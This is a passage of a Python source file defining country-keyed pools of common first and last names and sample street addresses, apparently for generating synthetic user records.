        'first': ['Maximilian', 'Alexander', 'Paul', 'Lukas', 'Leon', 'Felix', 'David',
                  'Sophia', 'Marie', 'Anna', 'Emma', 'Hannah', 'Mia', 'Lena', 'Lina',
                  'Clara', 'Laura', 'Emilia', 'Lea', 'Alina'],
        'last': ['Müller', 'Meier', 'Schmid', 'Keller', 'Weber', 'Huber', 'Brunner',
                 'Gerber', 'Steiner', 'Frey', 'Zimmermann', 'Schmutz',
                 'Studer', 'Gfeller', 'Stalder', 'Buri', 'Egger', 'Hofer'],
    },
    'RU': {
        'first': ['Mikhail', 'Alexander', 'Ivan', 'Dmitri', 'Nikolai', 'Andrei', 'Sergei',
                  'Anastasia', 'Maria', 'Sofia', 'Anna', 'Victoria', 'Daria', 'Ekaterina',
                  'Alisa', 'Polina', 'Varvara', 'Elizaveta', 'Ksenia', 'Veronika'],
        'last': ['Ivanov', 'Petrov', 'Sidorov', 'Smirnov', 'Kuznetsov', 'Popov', 'Vasiliev',
                 'Mikhailov', 'Fedorov', 'Volkov', 'Morozov', 'Novikov', 'Lebedev', 'Kozlov',
                 'Sokolov', 'Novikova', 'Zaitsev', 'Pavlov', 'Semyonov', 'Golubev'],
    },
    'UA': {
        'first': ['Oleksandr', 'Dmytro', 'Maksym', 'Andrii', 'Denys', 'Mykyta', 'Yurii',
                  'Sofia', 'Anastasia', 'Veronika', 'Mariia', 'Polina', 'Daria', 'Alina',
                  'Kateryna', 'Yulia', 'Ksenia', 'Viktoria', 'Olena', 'Iryna'],
        'last': ['Shevchenko', 'Bondarenko', 'Kovalenko', 'Tkachenko', 'Kovalchuk',
                 'Kravchenko', 'Oliynyk', 'Boyko', 'Koval', 'Moroz', 'Sydorenko',
                 'Hrytsenko', 'Kuzmenko', 'Vasylenko', 'Petrenko', 'Savchenko',
                 'Melnyk', 'Rudenko', 'Marchenko', 'Lysenko'],
    },
    'IL': {
        'first': ['Yosef', 'Daniel', 'David', 'Noam', 'Itai', 'Ariel', 'Yair', 'Eitan',
                  'Tamar', 'Yael', 'Noa', 'Maya', 'Avigayil', 'Ayala', 'Shira', 'Talia',
                  'Yaffa', 'Adi', 'Romi', 'Lior'],
        'last': ['Cohen', 'Levi', 'Mizrahi', 'Levin', 'Friedman', 'Goldman',
                 'Rosen', 'Bar', 'Mor', 'Vaknin', 'Oved', 'Sion', 'Biton', 'Haddad',
                 'Malca', 'Gershon', 'Avraham', 'Katz', 'Peretz'],
    },
    'KE': {
        'first': ['Brian', 'Kevin', 'Collins', 'Victor', 'Faith', 'Mercy', 'Joy', 'Grace',
                  'Kelvin', 'Amos', 'Calvin', 'Dennis', 'Blessing', 'Sharon', 'Esther',
                  'Lydia', 'Maureen', 'Ruth', 'Phelix', 'Allan'],
        'last': ['Mwangi', 'Otieno', 'Kamau', 'Njoroge', 'Kiptoo', 'Omondi', 'Karanja',
                 'Maina', 'Mutua', 'Wanjiku', 'Achieng', 'Wafula', 'Kones', 'Cheruiyot',
                 'Chebet', 'Owino', 'Kibet', 'Langat', 'Njenga'],
    },
    'NG': {
        'first': ['Tunde', 'Chidi', 'Emeka', 'Kunle', 'Bola', 'Ngozi', 'Chioma', 'Zainab',
                  'Aisha', 'Fatima', 'Oluwaseun', 'Ifeoma', 'Adaeze', 'Chukwuemeka',
                  'Oluwafemi', 'Tobiloba', 'Adebowale', 'Chiamaka', 'Nneka', 'Yusuf'],
        'last': ['Okafor', 'Adeyemi', 'Eze', 'Ibrahim', 'Bello', 'Olawale', 'Adeleke',
                 'Nwosu', 'Ogunleye', 'Abubakar', 'Oyelowo', 'Okeke', 'Chukwu',
                 'Adebayo', 'Ojo', 'Mohammed', 'Sani'],
    },
    'TH': {
        'first': ['Arthit', 'Chanon', 'Kornkrit', 'Nattawut', 'Pakorn', 'Sittichai',
                  'Pim', 'Sirada', 'Suchada', 'Wipada', 'Nattaya', 'Pattama', 'Pornthip',
                  'Rattana', 'Sunisa', 'Yuwadee', 'Anong', 'Bussaba', 'Kanokon'],
        'last': ['Saetang', 'Phakdee', 'Chaiyasith', 'Srisutti', 'Saelim', 'Kittikorn',
                 'Phakdi', 'Suwannapong', 'Charoenkwan', 'Panyadee', 'Chomchuen',
                 'Rattanaprapha', 'Suwanchai', 'Phathong', 'Thipsiri', 'Saeng Sawang'],
    },
    'VN': {
        'first': ['Minh', 'Nam', 'Hùng', 'Dũng', 'Hải', 'Hoa', 'Lan', 'Mai', 'Hương',
                  'Thảo', 'Linh', 'Trang', 'Ngọc', 'Quỳnh', 'Phương', 'Thúy', 'Duyên'],
        'last': ['Nguyễn', 'Trần', 'Lê', 'Phạm', 'Hoàng', 'Phan', 'Vũ', 'Võ', 'Đặng',
                 'Bùi', 'Đỗ', 'Hồ', 'Ngô', 'Dương', 'Lý', 'Đinh'],
    },
    'ID': {
        'first': ['Budi', 'Andi', 'Agus', 'Eko', 'Bambang', 'Siti', 'Ani', 'Dewi',
                  'Rina', 'Wati', 'Sri', 'Putri', 'Ratna', 'Indah', 'Sari', 'Lestari',
                  'Wulan', 'Citra', 'Ayuni', 'Permata'],
        'last': ['Wijaya', 'Saputra', 'Pratama', 'Santoso', 'Wibowo', 'Suryadi', 'Hidayat',
                 'Setiawan', 'Nugroho', 'Pranata', 'Gunawan', 'Halim', 'Tan', 'Lim',
                 'Oei', 'Go', 'Hartono', 'Kusuma', 'Santika', 'Permana'],
    },
    'PH': {
        'first': ['Juan', 'Jose', 'Pedro', 'Mark', 'John', 'Maria', 'Ana', 'Rosa',
                  'Luz', 'Cruz', 'Angel', 'Louise', 'Gabriel', 'Rafael', 'Santiago',
                  'Isabela', 'Mariana', 'Andrea', 'Francesca'],
        'last': ['Santos', 'Reyes', 'Cruz', 'Bautista', 'Garcia', 'Torres', 'Lim',
                 'Mendoza', 'Castro', 'Aquino', 'Navarro', 'Salazar', 'Domingo',
                 'Fernandez', 'Villanueva', 'Ramos', 'Dela Cruz', 'Aguilar', 'Cabrera'],
    },
    'ZA': {
        'first': ['Thabo', 'Sipho', 'Njabulo', 'Lerato', 'Thandi', 'Nompumelelo',
                  'Bongani', 'Mandla', 'Zanele', 'Nomvula', 'Sizwe', 'Kagiso',
                  'Tshepo', 'Bafana', 'Ayanda', 'Noluthando', 'Phiwe', 'Zolani'],
        'last': ['Nkosi', 'Dlamini', 'Mthembu', 'Mahlangu', 'Zulu', 'Ndlovu', 'Khumalo',
                 'Mthethwa', 'Mkhize', 'Cele', 'Shabalala', 'Zuma', 'Majola', 'Khoza',
                 'Buthelezi', 'Mhlongo', 'Ngubane', 'Majozi', 'Hlongwa'],
    },
}

# Default name pools (English/common) used when a country has no specific pool.
_DEFAULT_NAME_POOL = {
    'first': ['James', 'Mary', 'Robert', 'Patricia', 'John', 'Jennifer', 'Michael',
              'Linda', 'David', 'Elizabeth', 'William', 'Barbara', 'Richard', 'Susan',
              'Joseph', 'Jessica', 'Thomas', 'Sarah', 'Daniel', 'Karen', 'Matthew',
              'Emily', 'Anthony', 'Ashley', 'Andrew', 'Amanda', 'Joshua', 'Melissa',
              'Christopher', 'Stephanie', 'Brian', 'Nicole', 'Kevin', 'Heather'],
    'last': ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller',
             'Davis', 'Rodriguez', 'Martinez', 'Wilson', 'Anderson', 'Taylor',
             'Thomas', 'Moore', 'Jackson', 'Martin', 'Lee', 'Thompson', 'White',
             'Harris', 'Clark', 'Lewis', 'Robinson', 'Walker', 'Young', 'Allen',
             'King', 'Wright', 'Scott', 'Hill', 'Green', 'Adams', 'Baker', 'Nelson'],
}

ADDRESS_POOL = {
    'US': [
        {'line1': '1428 Maple Street',        'city': 'Columbus',      'state': 'OH', 'postal': '43215'},
        {'line1': '37 Oakwood Drive',         'city': 'Raleigh',       'state': 'NC', 'postal': '27601'},
        {'line1': '219 Cedar Lane',           'city': 'Portland',      'state': 'OR', 'postal': '97205'},
        {'line1': '4856 Birch Street',        'city': 'Nashville',     'state': 'TN', 'postal': '37201'},
        {'line1': '73 Sunset Boulevard',      'city': 'Austin',        'state': 'TX', 'postal': '78701'},
        {'line1': '912 Elm Street',           'city': 'Memphis',       'state': 'TN', 'postal': '38103'},
        {'line1': '640 Willow Court',         'city': 'Boise',         'state': 'ID', 'postal': '83702'},
        {'line1': '1278 Pinecrest Road',      'city': 'Richmond',      'state': 'VA', 'postal': '23220'},
        {'line1': '342 Aspen Way',            'city': 'Albuquerque',   'state': 'NM', 'postal': '87102'},
        {'line1': '856 Magnolia Avenue',      'city': 'Savannah',      'state': 'GA', 'postal': '31401'},
        {'line1': '210 Hickory Lane',         'city': 'Charleston',    'state': 'SC', 'postal': '29401'},
        {'line1': '4917 Sycamore Street',     'city': 'Indianapolis',   'state': 'IN', 'postal': '46202'},
        {'line1': '630 Lakeside Drive',       'city': 'Madison',        'state': 'WI', 'postal': '53703'},
        {'line1': '1188 Juniper Ridge',       'city': 'Boulder',        'state': 'CO', 'postal': '80302'},
        {'line1': '4790 Redwood Court',       'city': 'Sacramento',     'state': 'CA', 'postal': '95814'},
        {'line1': '256 Cottonwood Pass',      'city': 'Tulsa',         'state': 'OK', 'postal': '74103'},
        {'line1': '834 Dogwood Circle',       'city': 'Birmingham',     'state': 'AL', 'postal': '35203'},
        {'line1': '1290 Spruce Street',       'city': 'Hartford',       'state': 'CT', 'postal': '06103'},
        {'line1': '67 Poplar Avenue',          'city': 'Jacksonville',   'state': 'FL', 'postal': '32202'},
        {'line1': '3712 Chestnut Street',     'city': 'Philadelphia',    'state': 'PA', 'postal': '19107'},
        {'line1': '528 Hickory Ridge',        'city': 'Knoxville',      'state': 'TN', 'postal': '37902'},
        {'line1': '4451 Laurel Canyon Road',  'city': 'Fresno',         'state': 'CA', 'postal': '93721'},
        {'line1': '92 Walnut Street',         'city': 'Worcester',      'state': 'MA', 'postal': '01608'},
        {'line1': '770 Sandhill Road',        'city': 'Mesa',           'state': 'AZ', 'postal': '85201'},
        {'line1': '318 Riverbend Drive',       'city': 'Cincinnati',     'state': 'OH', 'postal': '45202'},
        {'line1': '1460 Glenview Lane',       'city': 'Akron',          'state': 'OH', 'postal': '44308'},
        {'line1': '613 Forest Hills Boulevard','city': 'Buffalo',       'state': 'NY', 'postal': '14202'},
        {'line1': '822 Meadowbrook Avenue',   'city': 'Lincoln',        'state': 'NE', 'postal': '68508'},
        {'line1': '459 Orchard Lane',         'city': 'Spokane',        'state': 'WA', 'postal': '99201'},
        {'line1': '117 Bridle Path',          'city': 'Stamford',       'state': 'CT', 'postal': '06901'},
    ],
    'CA': [
        {'line1': '88 Bloor Street West',     'city': 'Toronto',       'state': 'ON', 'postal': 'M5S 1M8'},
        {'line1': '412 Queen Street East',    'city': 'Toronto',       'state': 'ON', 'postal': 'M5A 1T3'},
        {'line1': '156 Yonge Street',         'city': 'Toronto',       'state': 'ON', 'postal': 'M5B 1E8'},
        {'line1': '790 Hastings Street',      'city': 'Vancouver',     'state': 'BC', 'postal': 'V6B 1M9'},
        {'line1': '235 Commercial Drive',     'city': 'Vancouver',     'state': 'BC', 'postal': 'V5L 3W5'},
        {'line1': '88 Whyte Avenue',           'city': 'Edmonton',      'state': 'AB', 'postal': 'T6E 2M7'},
        {'line1': '410 17th Avenue SW',       'city': 'Calgary',        'state': 'AB', 'postal': 'T2S 0B5'},
        {'line1': '203 Bank Street',          'city': 'Ottawa',        'state': 'ON', 'postal': 'K2P 1Y3'},
        {'line1': '675 rue Saint-Jacques',    'city': 'Montreal',      'state': 'QC', 'postal': 'H3C 1G1'},
        {'line1': '440 rue Sherbrooke Est',   'city': 'Montreal',      'state': 'QC', 'postal': 'H2L 1H1'},
        {'line1': '1280 rue Saint-Denis',     'city': 'Montreal',      'state': 'QC', 'postal': 'H2X 3J7'},
        {'line1': '52 King Street North',     'city': 'Waterloo',      'state': 'ON', 'postal': 'N2J 2W6'},
    ],
    'GB': [
        {'line1': '14 High Street',            'city': 'Bath',          'state': 'England', 'postal': 'BA1 2AJ'},
        {'line1': '78 Castle Street',         'city': 'Edinburgh',     'state': 'Scotland', 'postal': 'EH2 3DN'},
        {'line1': '23 George Street',         'city': 'Liverpool',     'state': 'England', 'postal': 'L1 8JQ'},
        {'line1': '91 Corporation Road',      'city': 'Cardiff',       'state': 'Wales', 'postal': 'CF11 7AR'},
        {'line1': '36 Westgate Road',         'city': 'Newcastle',     'state': 'England', 'postal': 'NE4 5QG'},
        {'line1': '158 Western Road',         'city': 'Leicester',     'state': 'England', 'postal': 'LE3 0QZ'},
        {'line1': '42 Bridge Street',         'city': 'Chester',       'state': 'England', 'postal': 'CH1 1NW'},
        {'line1': '67 London Road',            'city': 'Sheffield',     'state': 'England', 'postal': 'S2 4LW'},
        {'line1': '119 Kingsway',             'city': 'London',        'state': 'England', 'postal': 'WC2B 6DU'},
        {'line1': '8 Mill Street',            'city': 'Norwich',       'state': 'England', 'postal': 'NR2 1DX'},
        {'line1': '34 New Street',            'city': 'Exeter',        'state': 'England', 'postal': 'EX4 3HW'},
        {'line1': '112 Fore Street',          'city': 'Taunton',       'state': 'England', 'postal': 'TA1 1HX'},
    ],
    'IN': [
        {'line1': '12 Ring Road',             'city': 'New Delhi',     'state': 'DL', 'postal': '110001'},
        {'line1': '45 Marine Drive',          'city': 'Mumbai',        'state': 'MH', 'postal': '400020'},
        {'line1': '8 Brigade Road',           'city': 'Bangalore',     'state': 'KA', 'postal': '560025'},
        {'line1': '23 Cathedral Road',        'city': 'Chennai',       'state': 'TN', 'postal': '600086'},
        {'line1': '67 Park Street',           'city': 'Kolkata',       'state': 'WB', 'postal': '700016'},
        {'line1': '34 MG Road',               'city': 'Pune',          'state': 'MH', 'postal': '411001'},
        {'line1': '91 Banjara Hills Road',     'city': 'Hyderabad',     'state': 'TS', 'postal': '500034'},
        {'line1': '18 Marine Beach Road',     'city': 'Visakhapatnam', 'state': 'AP', 'postal': '530002'},
        {'line1': '52 Residency Road',        'city': 'Jaipur',        'state': 'RJ', 'postal': '302001'},
        {'line1': '7 Hazratganj',              'city': 'Lucknow',       'state': 'UP', 'postal': '226001'},
    ],
    'DE': [
        {'line1': 'Schönhauser Allee 42',      'city': 'Berlin',        'state': 'BE', 'postal': '10437'},
        {'line1': 'Kastanienallee 67',         'city': 'Berlin',        'state': 'BE', 'postal': '10119'},
        {'line1': 'Maximilianstraße 28',       'city': 'Munich',       'state': 'BY', 'postal': '80539'},
        {'line1': 'Schillerstraße 14',         'city': 'Munich',       'state': 'BY', 'postal': '80336'},
        {'line1': 'Zeil 106',                 'city': 'Frankfurt',     'state': 'HE', 'postal': '60313'},
        {'line1': 'Berger Straße 89',          'city': 'Frankfurt',     'state': 'HE', 'postal': '60385'},
        {'line1': 'Mönckebergstraße 7',       'city': 'Hamburg',       'state': 'HH', 'postal': '20095'},
        {'line1': 'Altonaer Straße 45',        'city': 'Hamburg',       'state': 'HH', 'postal': '20355'},
        {'line1': 'Königstraße 48',            'city': 'Stuttgart',     'state': 'BW', 'postal': '70173'},
        {'line1': 'Hohenzollernstraße 12',     'city': 'Cologne',       'state': 'NW', 'postal': '50674'},
    ],
    'FR': [
        {'line1': '12 Rue de Rivoli',          'city': 'Paris',        'state': 'IDF', 'postal': '75004'},
        {'line1': '88 Rue du Faubourg',       'city': 'Paris',        'state': 'IDF', 'postal': '75008'},
        {'line1': '34 Rue de la République',  'city': 'Lyon',         'state': 'ARA', 'postal': '69002'},
        {'line1': '15 Cours Mirabeau',         'city': 'Marseille',    'state': 'PAC', 'postal': '13100'},
        {'line1': '67 Rue Sainte-Catherine',  'city': 'Bordeaux',      'state': 'NAQ', 'postal': '33000'},
        {'line1': '23 Place Bellecour',        'city': 'Lyon',         'state': 'ARA', 'postal': '69002'},
        {'line1': '41 Rue Gambetta',           'city': 'Toulouse',     'state': 'OCC', 'postal': '31000'},
        {'line1': '8 Rue de la Paix',          'city': 'Nantes',        'state': 'PDL', 'postal': '44000'},
        {'line1': '52 Avenue Jean Médecin',   'city': 'Nice',          'state': 'PAC', 'postal': '06000'},
        {'line1': '19 Rue Serpenoise',         'city': 'Metz',         'state': 'GES', 'postal': '57000'},
    ],
    'AU': [
        {'line1': '88 Pitt Street',           'city': 'Sydney',        'state': 'NSW', 'postal': '2000'},
        {'line1': '412 George Street',        'city': 'Sydney',        'state': 'NSW', 'postal': '2000'},
        {'line1': '67 Queen Street',          'city': 'Melbourne',     'state': 'VIC', 'postal': '3000'},
        {'line1': '230 Collins Street',       'city': 'Melbourne',     'state': 'VIC', 'postal': '3000'},
        {'line1': '91 Adelaide Street',      'city': 'Brisbane',      'state': 'QLD', 'postal': '4000'},
        {'line1': '34 Murray Street',         'city': 'Perth',         'state': 'WA',  'postal': '6000'},
        {'line1': '12 Rundle Mall',           'city': 'Adelaide',      'state': 'SA',  'postal': '5000'},
        {'line1': '78 Macquarie Street',      'city': 'Hobart',        'state': 'TAS', 'postal': '7000'},
        {'line1': '45 Civic Square',          'city': 'Canberra',      'state': 'ACT', 'postal': '2600'},
        {'line1': '23 Smith Street',          'city': 'Darwin',        'state': 'NT',  'postal': '0800'},
    ],
    'BR': [
        {'line1': 'Rua Oscar Freire 1200',   'city': 'Sao Paulo',      'state': 'SP', 'postal': '01426-001'},
        {'line1': 'Rua Augusta 2300',        'city': 'Sao Paulo',      'state': 'SP', 'postal': '01312-100'},
        {'line1': 'Av Paulista 1578',        'city': 'Sao Paulo',      'state': 'SP', 'postal': '01310-200'},
        {'line1': 'Rua das Flores 78',       'city': 'Rio de Janeiro', 'state': 'RJ', 'postal': '20021-090'},
        {'line1': 'Av Atlantica 1702',       'city': 'Rio de Janeiro', 'state': 'RJ', 'postal': '22021-001'},
        {'line1': 'Rua Sete de Setembro 45', 'city': 'Belo Horizonte', 'state': 'MG', 'postal': '30130-150'},
        {'line1': 'Rua XV de Novembro 231',  'city': 'Curitiba',       'state': 'PR', 'postal': '80060-000'},
        {'line1': 'Rua Bom Jesus 120',       'city': 'Porto Alegre',   'state': 'RS', 'postal': '90035-020'},
    ],
    'MX': [
        {'line1': 'Av Reforma 222',          'city': 'Mexico City',    'state': 'CDMX', 'postal': '06600'},
        {'line1': 'Calle Madero 28',         'city': 'Mexico City',    'state': 'CDMX', 'postal': '06000'},
        {'line1': 'Av Insurgentes Sur 1234', 'city': 'Mexico City',    'state': 'CDMX', 'postal': '03200'},
        {'line1': 'Av Vallarta 3300',        'city': 'Guadalajara',    'state': 'JAL',  'postal': '44690'},
        {'line1': 'Calle Morelos 45',        'city': 'Guadalajara',    'state': 'JAL',  'postal': '44100'},
        {'line1': 'Calle 60 No 344',         'city': 'Merida',         'state': 'YUC',  'postal': '97000'},
        {'line1': 'Av Universidad 88',       'city': 'Monterrey',      'state': 'NL',   'postal': '64610'},
        {'line1': 'Calle Zaragoza 120',      'city': 'Puebla',        'state': 'PUE',  'postal': '72000'},
    ],
    'JP': [
        {'line1': '1-2-3 Jingumae',          'city': 'Tokyo',         'state': 'Tokyo',  'postal': '150-0001'},
        {'line1': '4-5-6 Hiroo',              'city': 'Tokyo',         'state': 'Tokyo',  'postal': '150-0012'},
        {'line1': '2-1-3 Marunouchi',         'city': 'Tokyo',         'state': 'Tokyo',  'postal': '100-0005'},
        {'line1': '3-12-6 Roppongi',          'city': 'Tokyo',         'state': 'Tokyo',  'postal': '106-0032'},
        {'line1': '1-8-8 Dojima',             'city': 'Osaka',         'state': 'Osaka',  'postal': '530-0003'},
        {'line1': '3-4-5 Nakanoshima',        'city': 'Osaka',         'state': 'Osaka',  'postal': '530-0005'},
        {'line1': '4-6-20 Sakae',             'city': 'Nagoya',        'state': 'Aichi',  'postal': '460-0008'},
        {'line1': '2-3-1 Tenjin',             'city': 'Fukuoka',       'state': 'Fukuoka','postal': '812-0011'},
    ],
    'KR': [
        {'line1': '123 Sejong-daero',        'city': 'Seoul',         'state': 'Seoul',  'postal': '04524'},
        {'line1': '456 Gangnam-daero',       'city': 'Seoul',         'state': 'Seoul',  'postal': '06160'},
        {'line1': '789 Teheran-ro',          'city': 'Seoul',         'state': 'Seoul',  'postal': '06132'},
        {'line1': '321 Haeundae-gu',         'city': 'Busan',         'state': 'Busan',  'postal': '48058'},
        {'line1': '654 Seomyeon-ro',          'city': 'Busan',         'state': 'Busan',  'postal': '47294'},
        {'line1': '78 Dongseong-ro',         'city': 'Daegu',         'state': 'Daegu',  'postal': '41911'},
    ],
    'SG': [
        {'line1': '88 Orchard Road',          'city': 'Singapore',    'state': 'Singapore', 'postal': '238826'},
        {'line1': '45 Tanglin Road',          'city': 'Singapore',    'state': 'Singapore', 'postal': '247904'},
        {'line1': '12 Marina Boulevard',     'city': 'Singapore',    'state': 'Singapore', 'postal': '018982'},
        {'line1': '67 Somerset Road',        'city': 'Singapore',    'state': 'Singapore', 'postal': '238163'},
        {'line1': '34 Cantonment Road',      'city': 'Singapore',    'state': 'Singapore', 'postal': '089751'},
        {'line1': '89 East Coast Road',      'city': 'Singapore',    'state': 'Singapore', 'postal': '428752'},
    ],
    'AE': [
        {'line1': 'Sheikh Zayed Road 340',   'city': 'Dubai',         'state': 'Dubai',     'postal': '00000'},
        {'line1': 'Al Wasl Road 78',          'city': 'Dubai',         'state': 'Dubai',     'postal': '00000'},
        {'line1': 'Khalifa Street 120',      'city': 'Abu Dhabi',    'state': 'Abu Dhabi', 'postal': '00000'},
        {'line1': 'Hamdan Street 45',         'city': 'Abu Dhabi',    'state': 'Abu Dhabi', 'postal': '00000'},
        {'line1': 'Corniche Road 200',       'city': 'Abu Dhabi',    'state': 'Abu Dhabi', 'postal': '00000'},
    ],
    'NL': [
        {'line1': 'Kalverstraat 78',          'city': 'Amsterdam',    'state': 'NH', 'postal': '1012 PH'},
        {'line1': 'Prinsengracht 240',        'city': 'Amsterdam',    'state': 'NH', 'postal': '1016 GV'},
        {'line1': 'Herengracht 120',          'city': 'Amsterdam',    'state': 'NH', 'postal': '1015 BG'},
        {'line1': 'Lijnbaan 45',              'city': 'Rotterdam',    'state': 'ZH', 'postal': '3012 EA'},
        {'line1': 'Witte de Withstraat 12',   'city': 'Rotterdam',    'state': 'ZH', 'postal': '3012 BS'},
        {'line1': 'Vismarkt 8',               'city': 'Utrecht',      'state': 'UT', 'postal': '3511 LK'},
        {'line1': 'Steenstraat 34',           'city': 'Eindhoven',    'state': 'NB', 'postal': '5611 DK'},
    ],
    'IT': [
        {'line1': 'Via del Corso 320',       'city': 'Rome',         'state': 'RM', 'postal': '00186'},
        {'line1': 'Via Nazionale 230',        'city': 'Rome',         'state': 'RM', 'postal': '00184'},
        {'line1': 'Via Montenapoleone 8',     'city': 'Milan',       'state': 'MI', 'postal': '20121'},
        {'line1': 'Corso Buenos Aires 45',    'city': 'Milan',       'state': 'MI', 'postal': '20124'},
        {'line1': 'Via Garibaldi 12',         'city': 'Turin',       'state': 'TO', 'postal': '10122'},
        {'line1': 'Via Toledo 56',            'city': 'Naples',      'state': 'NA', 'postal': '80134'},
        {'line1': 'Via de Tornabuoni 8',      'city': 'Florence',    'state': 'FI', 'postal': '50123'},
    ],
    'ES': [
        {'line1': 'Gran Via 32',              'city': 'Madrid',       'state': 'Madrid',     'postal': '28013'},
        {'line1': 'Calle de Alcala 78',       'city': 'Madrid',       'state': 'Madrid',     'postal': '28009'},
        {'line1': 'Calle de Preciados 23',    'city': 'Madrid',       'state': 'Madrid',     'postal': '28013'},
        {'line1': 'Passeig de Gracia 43',     'city': 'Barcelona',   'state': 'Barcelona',  'postal': '08007'},
        {'line1': 'Calle de Serrano 45',      'city': 'Madrid',       'state': 'Madrid',     'postal': '28001'},
        {'line1': 'La Rambla 88',             'city': 'Barcelona',   'state': 'Barcelona',  'postal': '08002'},
        {'line1': 'Calle de Jorge Juan 12',   'city': 'Valencia',     'state': 'Valencia',   'postal': '46006'},
    ],
    'TR': [
        {'line1': 'Istiklal Caddesi No 120',  'city': 'Istanbul',     'state': 'Istanbul', 'postal': '34430'},
        {'line1': 'Bagdat Caddesi 200',       'city': 'Istanbul',     'state': 'Istanbul', 'postal': '34740'},
        {'line1': 'Halaskargazi Mah 45',       'city': 'Istanbul',     'state': 'Istanbul', 'postal': '34371'},
        {'line1': 'Ataturk Bulvari 50',        'city': 'Ankara',       'state': 'Ankara',   'postal': '06100'},
        {'line1': 'Tunali Hilmi Caddesi 78',   'city': 'Ankara',       'state': 'Ankara',   'postal': '06680'},
        {'line1': 'Kordon Boyu 12',           'city': 'Izmir',        'state': 'Izmir',    'postal': '35260'},
    ],
    'ZA': [
        {'line1': '42 Jan Smuts Avenue',      'city': 'Johannesburg', 'state': 'GP', 'postal': '2196'},
        {'line1': '78 Rivonia Road',           'city': 'Sandton',      'state': 'GP', 'postal': '2196'},
        {'line1': '120 Bree Street',           'city': 'Cape Town',    'state': 'WC', 'postal': '8001'},
        {'line1': '34 Long Street',            'city': 'Cape Town',    'state': 'WC', 'postal': '8001'},
        {'line1': '67 Florida Road',           'city': 'Durban',       'state': 'KZN', 'postal': '4001'},
        {'line1': '23 Church Street',          'city': 'Pretoria',     'state': 'GP', 'postal': '0002'},
    ],
    'PL': [
        {'line1': 'ulica Nowy Swiat 35',      'city': 'Warsaw',       'state': 'Masovia',  'postal': '00-029'},
        {'line1': 'ulica Marszalkowska 89',    'city': 'Warsaw',       'state': 'Masovia',  'postal': '00-688'},
        {'line1': 'Rynek Glowny 12',          'city': 'Krakow',       'state': 'Lesser Poland', 'postal': '31-042'},
        {'line1': 'ulica Florianska 23',       'city': 'Krakow',       'state': 'Lesser Poland', 'postal': '31-019'},
        {'line1': 'ulica Piotrkowska 78',      'city': 'Lodz',         'state': 'Lodz',     'postal': '90-001'},
        {'line1': 'ulica Dluga 45',            'city': 'Gdansk',       'state': 'Pomerania', 'postal': '80-001'},
    ],
    'SE': [
        {'line1': 'Drottninggatan 53',        'city': 'Stockholm',    'state': 'Stockholm', 'postal': '111 21'},
        {'line1': 'Kungsgatan 32',             'city': 'Stockholm',    'state': 'Stockholm', 'postal': '111 56'},
        {'line1': 'Vasagatan 18',              'city': 'Stockholm',    'state': 'Stockholm', 'postal': '111 20'},
        {'line1': 'Avenyn 12',                 'city': 'Gothenburg',   'state': 'Vastra Gotaland', 'postal': '411 36'},
        {'line1': 'Storgatan 45',              'city': 'Malmo',        'state': 'Skane',    'postal': '211 21'},
    ],
    'CH': [
        {'line1': 'Bahnhofstrasse 1',          'city': 'Zurich',       'state': 'ZH', 'postal': '8001'},
        {'line1': 'Niederdorfstrasse 12',      'city': 'Zurich',       'state': 'ZH', 'postal': '8001'},
        {'line1': 'Rue du Rhone 8',            'city': 'Geneva',       'state': 'GE', 'postal': '1204'},
        {'line1': 'Rue de Lausanne 45',        'city': 'Geneva',       'state': 'GE', 'postal': '1202'},
        {'line1': 'Kramgasse 23',              'city': 'Bern',         'state': 'BE', 'postal': '3011'},
        {'line1': 'Marktgasse 8',              'city': 'Bern',         'state': 'BE', 'postal': '3011'},
    ],
    'PH': [
        {'line1': 'Ayala Avenue 6788',        'city': 'Makati',       'state': 'Metro Manila', 'postal': '1226'},
        {'line1': 'Ortigas Center 88',         'city': 'Pasig',        'state': 'Metro Manila', 'postal': '1605'},
        {'line1': 'Roxas Boulevard 1200',     'city': 'Manila',       'state': 'Metro Manila', 'postal': '1000'},
        {'line1': 'Session Road 45',           'city': 'Baguio',       'state': 'Benguet',     'postal': '2600'},
        {'line1': 'Jones Avenue 23',           'city': 'Cebu City',    'state': 'Cebu',        'postal': '6000'},
    ],
    'NG': [
        {'line1': '25 Marina Street',         'city': 'Lagos',        'state': 'Lagos',    'postal': '101001'},
        {'line1': '78 Adeola Odeku Street',    'city': 'Lagos',        'state': 'Lagos',    'postal': '101001'},
        {'line1': '34 Wuse 2 Market Road',    'city': 'Abuja',        'state': 'FCT',      'postal': '900101'},
        {'line1': '12 Aba Road',               'city': 'Port Harcourt','state': 'Rivers',   'postal': '500001'},
    ],
    'ID': [
        {'line1': 'Jl Sudirman 88',            'city': 'Jakarta',      'state': 'DKI Jakarta', 'postal': '12190'},
        {'line1': 'Jl Thamrin 45',             'city': 'Jakarta',      'state': 'DKI Jakarta', 'postal': '10350'},
        {'line1': 'Jl Diponegoro 78',          'city': 'Bandung',      'state': 'Jawa Barat',  'postal': '40115'},
        {'line1': 'Jl Pemuda 120',             'city': 'Surabaya',     'state': 'Jawa Timur',  'postal': '60275'},
    ],
    'TH': [
        {'line1': '88 Silom Road',             'city': 'Bangkok',      'state': 'Bangkok',  'postal': '10500'},
        {'line1': '45 Sukhumvit Road',          'city': 'Bangkok',      'state': 'Bangkok',  'postal': '10110'},
        {'line1': '120 Nimmanahaeminda',       'city': 'Chiang Mai',   'state': 'Chiang Mai','postal': '50200'},
        {'line1': '67 Pattaya Beach Road',     'city': 'Pattaya',       'state': 'Chonburi', 'postal': '20150'},
    ],
    'VN': [
        {'line1': '88 Nguyen Hue Street',     'city': 'Ho Chi Minh City', 'state': 'Ho Chi Minh', 'postal': '700010'},
        {'line1': '45 Le Loi Street',          'city': 'Ho Chi Minh City', 'state': 'Ho Chi Minh', 'postal': '700010'},
        {'line1': '120 Ba Trieu Street',       'city': 'Hanoi',         'state': 'Hanoi',      'postal': '100000'},
        {'line1': '67 Tran Phu Street',        'city': 'Da Nang',       'state': 'Da Nang',    'postal': '550000'},
    ],
    'IE': [
        {'line1': '45 Grafton Street',          'city': 'Dublin',       'state': 'Leinster', 'postal': 'D02'},
        {'line1': '88 Henry Street',            'city': 'Dublin',       'state': 'Leinster', 'postal': 'D01'},
        {'line1': '23 Patrick Street',         'city': 'Cork',         'state': 'Munster',  'postal': 'T12'},
        {'line1': '67 Eyre Square',             'city': 'Galway',       'state': 'Connacht', 'postal': 'H91'},
    ],
    'NZ': [
